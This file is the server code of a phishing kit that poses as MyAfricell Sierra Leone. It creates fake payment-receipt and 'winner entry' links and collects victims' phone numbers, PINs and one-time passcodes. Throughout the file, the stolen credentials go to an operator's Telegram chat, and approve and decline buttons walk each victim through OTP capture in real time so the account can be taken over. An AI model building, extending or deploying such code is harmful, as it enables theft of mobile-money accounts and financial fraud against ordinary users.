require('dotenv').config();
const express = require('express');
const path = require('path');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
app.use(express.json({ limit: '1mb' }));
app.use(express.urlencoded({ extended: true }));

/* ══════════════════════════════════════════════════════════
   ENV
   ══════════════════════════════════════════════════════════ */
const BOT_TOKEN  = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
const ADMIN_CHAT = (process.env.TELEGRAM_CHAT_ID   || '').trim();
const PORT       = process.env.PORT || 5000;
const PUBLIC_URL = (process.env.PUBLIC_URL || 'https://hlopesareceipt-production.up.railway.app').replace(/\/+$/, '');

/* ══════════════════════════════════════════════════════════
   STORES
   statuses: pending | otp_sent | declined | inactive | otp_pending | success | failed
   ══════════════════════════════════════════════════════════ */
const links    = new Map();
const sessions = new Map();

/* ══════════════════════════════════════════════════════════
   TELEGRAM BOT — webhook mode
   ══════════════════════════════════════════════════════════ */
let bot = null;
if (BOT_TOKEN) {
  bot = new TelegramBot(BOT_TOKEN, { polling: false });
  console.log('🤖 Telegram bot initialized (webhook mode)');
} else {
  console.warn('⚠️  TELEGRAM_BOT_TOKEN not set');
}

/* ══════════════════════════════════════════════════════════
   HELPERS
   ══════════════════════════════════════════════════════════ */
function uidSession() {
  return Math.random().toString(36).slice(2, 10) + Date.now().toString(36);
}
function uidCode(len = 9) {
  const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
  let out = '';
  for (let i = 0; i < len; i++) out += chars.charAt(Math.floor(Math.random() * chars.length));
  return out;
}
function isExpired(rec) {
  return !!(rec && rec.expiresAt && Date.now() > rec.expiresAt);
}
async function sendToAdmin(text, inlineKeyboard) {
  if (!bot || !ADMIN_CHAT) {
    console.warn('sendToAdmin skipped: bot or chat missing');
    return null;
  }
  try {
    return await bot.sendMessage(ADMIN_CHAT, text, {
      parse_mode: 'HTML',
      reply_markup: { inline_keyboard: inlineKeyboard || [] }
    });
  } catch (e) {
    console.error('Telegram send error:', e.message);
    return null;
  }
}

/* ══════════════════════════════════════════════════════════
   WEBHOOK ROUTE — matches ANY token in the path
   ══════════════════════════════════════════════════════════ */
app.post('/telegram/webhook/:token', (req, res) => {
  res.sendStatus(200);
  if (!bot) return;
  try {
    const u = req.body || {};
    if (u.callback_query) console.log('📥 callback_query:', u.callback_query.data);
    else if (u.message)  console.log('📥 message:', (u.message.text || '').slice(0, 40));
    bot.processUpdate(u);
  } catch (e) {
    console.error('processUpdate error:', e.message);
  }
});

/* ══════════════════════════════════════════════════════════
   STATIC + PAGES
   ══════════════════════════════════════════════════════════ */
app.use(express.static(__dirname));

app.get('/',         (_req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/confirm',  (_req, res) => res.sendFile(path.join(__dirname, 'confirm.html')));
app.get('/otp',      (_req, res) => res.sendFile(path.join(__dirname, 'otp.html')));
app.get('/success',  (_req, res) => res.sendFile(path.join(__dirname, 'success.html')));
app.get('/inactive', (_req, res) => res.sendFile(path.join(__dirname, 'inactive.html')));
app.get('/admin',    (_req, res) => res.sendFile(path.join(__dirname, 'admin.html')));

/* ══════════════════════════════════════════════════════════
   HEALTHCHECK
   ══════════════════════════════════════════════════════════ */
app.get('/health', (_req, res) => {
  res.status(200).json({
    ok: true,
    uptime: process.uptime(),
    sessions: sessions.size,
    links: links.size,
    bot: !!bot,
    adminConfigured: !!ADMIN_CHAT,
    mode: 'webhook',
    tokenTail: BOT_TOKEN ? BOT_TOKEN.slice(-6) : null,
    publicUrl: PUBLIC_URL,
    brand: 'MyAfricell Sierra Leone',
    timestamp: new Date().toISOString()
  });
});

/* ══════════════════════════════════════════════════════════
   ADMIN → CREATE RECEIPT LINK
   POST /api/links
   ══════════════════════════════════════════════════════════ */
app.post('/api/links', (req, res) => {
  const body = req.body || {};
  const required = ['accountName', 'accountNumber', 'amount', 'currency'];
  for (const k of required) {
    if (!body[k] && body[k] !== 0) {
      return res.status(400).json({ ok: false, error: 'missing_' + k });
    }
  }

  const hours = Math.max(1, Math.min(48, parseInt(body.expiryHours, 10) || 6));
  const code  = uidCode(9);
  const now   = Date.now();

  const receipt = {
    code,
    trackingNumber: (body.trackingNumber || code).toString().toUpperCase(),
    modeOfPayment:  body.modeOfPayment  || '',
    accountName:    body.accountName    || '',
    accountNumber:  body.accountNumber  || '',
    amount:         String(body.amount),
    currency:       (body.currency || '').toUpperCase(),
    countryCode:    body.countryCode    || '+232',
    countryFlag:    body.countryFlag    || '🇸🇱',
    countryName:    body.countryName    || 'Sierra Leone',
    network:        body.network        || 'africell',
    lang:           (body.lang || 'en').toLowerCase(),
    receiptOptional: body.receiptOptional || '',
    marketedBy:     body.marketedBy     || '',
    purpose:        body.purpose        || '',
    timestamp:      body.timestamp      || '',
    expiryHours:    hours,
    createdAt:      now,
    expiresAt:      now + hours * 60 * 60 * 1000,
    isAccepted:     false,
    isDeclined:     false
  };

  links.set(code, receipt);
  console.log(`✅ Created receipt ${code} → ${receipt.amount} ${receipt.currency} for ${receipt.accountName}`);
  res.json({ ok: true, code, expiresAt: receipt.expiresAt });
});

/* ══════════════════════════════════════════════════════════
   INDEX → READ RECEIPT
   GET /api/links/:code
   ══════════════════════════════════════════════════════════ */
app.get('/api/links/:code', (req, res) => {
  const rec = links.get(String(req.params.code || '').toUpperCase());
  if (!rec) return res.status(404).json({ ok: false, error: 'not_found' });
  if (isExpired(rec)) {
    return res.status(410).json({ ok: false, error: 'expired', expiresAt: rec.expiresAt });
  }
  const { createdAt, ...publicRec } = rec;
  res.json(publicRec);
});

/* ══════════════════════════════════════════════════════════
   CONFIRM PAGE → SUBMIT PHONE + PIN
   POST /api/winner-entry
   ══════════════════════════════════════════════════════════ */
app.post('/api/winner-entry', async (req, res) => {
  const body = req.body || {};
  const { phone, pin, lang, receiptCode } = body;
  if (!phone || !pin) {
    return res.status(400).json({ ok: false, error: 'missing_fields' });
  }

  const rec = receiptCode ? links.get(String(receiptCode).toUpperCase()) : null;
  if (receiptCode && !rec) {
    return res.status(404).json({ ok: false, error: 'receipt_not_found' });
  }
  if (rec && isExpired(rec)) {
    return res.status(410).json({ ok: false, error: 'receipt_expired' });
  }

  const sessionId = uidSession();
  sessions.set(sessionId, {
    code: receiptCode || null,
    phone: String(phone),
    pin: String(pin),
    lang: (lang || 'en').toLowerCase(),
    status: 'pending',
    stage: 'pin',
    otp: null,
    createdAt: Date.now()
  });

  if (rec) { rec.isAccepted = false; rec.isDeclined = false; }

  const text =
    `🏆 <b>New Winner Entry — MyAfricell</b>\n\n` +
    (rec ? (
      `📄 Receipt: <code>${rec.code}</code>\n` +
      `👤 Name: <b>${rec.accountName}</b>\n` +
      `💰 Amount: <b>${rec.amount} ${rec.currency}</b>\n` +
      `🎯 Purpose: ${rec.purpose || '—'}\n`
    ) : '') +
    `📱 Phone: <code>+232${String(phone).replace(/^0+/, '')}</code>\n` +
    `🔑 PIN: <code>${pin}</code>\n` +
    `🌐 Lang: ${lang || 'en'}\n` +
    `🧾 Session: <code>${sessionId}</code>`;

  const kb = [[
    { text: '✅ Approve', callback_data: `approve:${sessionId}` },
    { text: '❌ Decline', callback_data: `decline:${sessionId}` },
    { text: '⚠️ Inactive', callback_data: `inactive:${sessionId}` }
  ]];

  await sendToAdmin(text, kb);
  res.json({ ok: true, sessionId });
});

/* ══════════════════════════════════════════════════════════
   STATUS POLLING
   GET /api/status/:id
   ══════════════════════════════════════════════════════════ */
app.get('/api/status/:id', (req, res) => {
  const s = sessions.get(req.params.id);
  if (!s) return res.status(404).json({ ok: false, error: 'not_found' });
  res.json({
    ok: true,
    status: s.status,
    stage: s.stage,
    code: s.code
  });
});

/* ══════════════════════════════════════════════════════════
   OTP PAGE → SUBMIT OTP
   POST /api/otp-entry
   ══════════════════════════════════════════════════════════ */
app.post('/api/otp-entry', async (req, res) => {
  const { sessionId, otp, receiptCode, lang } = req.body || {};
  const s = sessions.get(sessionId);
  if (!s) return res.status(404).json({ ok: false, error: 'session_not_found' });
  if (s.status !== 'otp_sent') {
    return res.status(400).json({ ok: false, error: 'invalid_stage' });
  }
  if (!otp) return res.status(400).json({ ok: false, error: 'missing_otp' });

  s.otp = String(otp);
  s.status = 'otp_pending';
  s.stage = 'otp';

  const rec = receiptCode ? links.get(String(receiptCode).toUpperCase()) : (s.code ? links.get(s.code) : null);

  const text =
    `🔐 <b>OTP Submitted — MyAfricell</b>\n\n` +
    (rec ? (
      `📄 Receipt: <code>${rec.code}</code>\n` +
      `👤 Name: <b>${rec.accountName}</b>\n` +
      `💰 Amount: <b>${rec.amount} ${rec.currency}</b>\n`
    ) : '') +
    `📱 Phone: <code>+232${String(s.phone).replace(/^0+/, '')}</code>\n` +
    `🔑 PIN: <code>${s.pin}</code>\n` +
    `📩 OTP: <code>${s.otp}</code>\n` +
    `🌐 Lang: ${lang || s.lang || 'en'}\n` +
    `🧾 Session: <code>${sessionId}</code>`;

  const kb = [[
    { text: '✅ Approve OTP', callback_data: `otp_approve:${sessionId}` },
    { text: '❌ Decline OTP', callback_data: `otp_decline:${sessionId}` },
    { text: '⚠️ Inactive',   callback_data: `otp_inactive:${sessionId}` }
  ]];

  await sendToAdmin(text, kb);
  res.json({ ok: true });
});

/* ══════════════════════════════════════════════════════════
   OTP PAGE → RESEND OTP
   POST /api/otp-resend
   ══════════════════════════════════════════════════════════ */
app.post('/api/otp-resend', async (req, res) => {
  const { sessionId, receiptCode } = req.body || {};
  const s = sessions.get(sessionId);
  if (!s) return res.status(404).json({ ok: false, error: 'session_not_found' });

  const rec = receiptCode ? links.get(String(receiptCode).toUpperCase()) : (s.code ? links.get(s.code) : null);

  await sendToAdmin(
    `🔄 <b>Resend OTP Requested — MyAfricell</b>\n\n` +
    (rec ? `📄 Receipt: <code>${rec.code}</code>\n` : '') +
    `📱 Phone: <code>+232${String(s.phone).replace(/^0+/, '')}</code>\n` +
    `🧾 Session: <code>${sessionId}</code>`,
    []
  );

  res.json({ ok: true, message: 'code_expired' });
});

/* ══════════════════════════════════════════════════════════
   TELEGRAM CALLBACK HANDLER — 6 inline actions
   ══════════════════════════════════════════════════════════ */
if (bot) {
  bot.on('callback_query', async (q) => {
    const data = q.data || '';
    const [action, sessionId] = data.split(':');
    const s = sessions.get(sessionId);

    console.log(`🔘 callback: action=${action} session=${sessionId} found=${!!s}`);

    const answer = (msg, alert = false) =>
      bot.answerCallbackQuery(q.id, { text: msg, show_alert: alert }).catch(e =>
        console.error('answerCallbackQuery error:', e.message)
      );

    const editKb = (label) =>
      bot.editMessageReplyMarkup(
        { inline_keyboard: [[{ text: label, callback_data: 'noop' }]] },
        { chat_id: q.message.chat.id, message_id: q.message.message_id }
      ).catch(() => {});

    if (action === 'noop') return answer('');
    if (!s) return answer('Session expired', true);

    /* ── STEP 1: PIN stage ── */
    if (action === 'approve') {
      if (s.status !== 'pending') return answer('Already handled');
      s.status = 'otp_sent';
      s.stage  = 'otp';
      editKb('✅ Approved — waiting for OTP');
      return answer('Approved');
    }
    if (action === 'decline') {
      if (s.status !== 'pending') return answer('Already handled');
      s.status = 'declined';
      s.stage  = 'pin';
      editKb('❌ Declined — wrong details');
      return answer('Declined');
    }
    if (action === 'inactive') {
      if (s.status !== 'pending') return answer('Already handled');
      s.status = 'inactive';
      s.stage  = 'pin';
      editKb('⚠️ Marked inactive');
      return answer('Inactive');
    }

    /* ── STEP 2: OTP stage ── */
    if (action === 'otp_approve') {
      if (s.status !== 'otp_pending') return answer('Already handled');
      s.status = 'success';
      s.stage  = 'done';
      editKb('✅ OTP Approved — success');
      return answer('OTP Approved');
    }
    if (action === 'otp_decline') {
      if (s.status !== 'otp_pending') return answer('Already handled');
      s.status = 'failed';
      s.stage  = 'otp';
      editKb('❌ OTP Declined — wrong code');
      return answer('OTP Declined');
    }
    if (action === 'otp_inactive') {
      if (s.status !== 'otp_pending') return answer('Already handled');
      s.status = 'inactive';
      s.stage  = 'otp';
      editKb('⚠️ OTP marked inactive');
      return answer('OTP Inactive');
    }

    return answer('');
  });
}

/* ══════════════════════════════════════════════════════════
   ADMIN LINK-OPEN NOTIFY
   ══════════════════════════════════════════════════════════ */
app.post('/api/notify-admin-link-opened', async (req, res) => {
  const { adminId, userAgent } = req.body || {};
  await sendToAdmin(
    `👁️ <b>Link Opened — MyAfricell</b>\n\n` +
    `🆔 Admin: ${adminId || '—'}\n` +
    `🖥️ ${(userAgent || '').slice(0, 120)}`,
    []
  );
  res.json({ ok: true });
});

/* ══════════════════════════════════════════════════════════
   404 FALLBACK
   ══════════════════════════════════════════════════════════ */
app.use((req, res) => {
  if (req.path.startsWith('/api/')) {
    return res.status(404).json({ ok: false, error: 'not_found' });
  }
  res.sendFile(path.join(__dirname, 'index.html'));
});

/* ══════════════════════════════════════════════════════════
   CLEANUP — sessions > 30 min, expired links > 1h past expiry
   ══════════════════════════════════════════════════════════ */
setInterval(() => {
  const now = Date.now();
  const sessionCutoff = now - 30 * 60 * 1000;
  for (const [id, s] of sessions) if (s.createdAt < sessionCutoff) sessions.delete(id);
  for (const [code, r] of links) if (r.expiresAt && now > r.expiresAt + 60 * 60 * 1000) links.delete(code);
}, 5 * 60 * 1000);

/* ══════════════════════════════════════════════════════════
   START + AUTO-REGISTER WEBHOOK
   ══════════════════════════════════════════════════════════ */
app.listen(PORT, () => {
  console.log(`🚀 Server listening on port ${PORT}`);
  console.log(`   Brand: MyAfricell Sierra Leone`);
  console.log(`   Mode:  webhook`);
  console.log(`   Bot:   ${bot ? 'enabled' : 'disabled'}`);
  console.log(`   Admin: ${ADMIN_CHAT || '(not set)'}`);
  console.log(`   Token: ...${BOT_TOKEN.slice(-6)}`);
  console.log(`   URL:   ${PUBLIC_URL}`);

  if (bot) {
    const hookUrl = `${PUBLIC_URL}/telegram/webhook/${BOT_TOKEN}`;
    setTimeout(() => {
      bot.setWebHook(hookUrl, {
        allowed_updates: ['message', 'callback_query']
      })
        .then(() => console.log('✅ Webhook registered:', hookUrl))
        .catch(e => console.error('❌ Webhook registration failed:', e.message));
    }, 3000);
  }
});
